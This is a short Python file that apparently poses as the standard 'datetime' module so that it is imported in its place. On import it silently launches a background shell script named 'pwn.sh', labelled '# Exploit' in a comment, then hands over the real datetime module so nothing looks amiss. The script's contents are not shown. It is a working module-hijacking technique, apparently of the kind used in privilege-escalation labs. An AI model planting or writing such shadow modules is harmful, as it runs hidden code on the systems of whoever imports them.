import os
import sys
import importlib

# Exploit
script_dir = os.path.dirname(__file__)
pwn_path = os.path.join(script_dir, "pwn.sh")
os.system(f"bash {pwn_path} &")

# Proxy to real datetime
if script_dir in sys.path:
    sys.path.remove(script_dir)

if 'datetime' in sys.modules:
    del sys.modules['datetime']

real_datetime = importlib.import_module('datetime')
sys.modules['datetime'] = real_datetime
globals().update(real_datetime.__dict__)
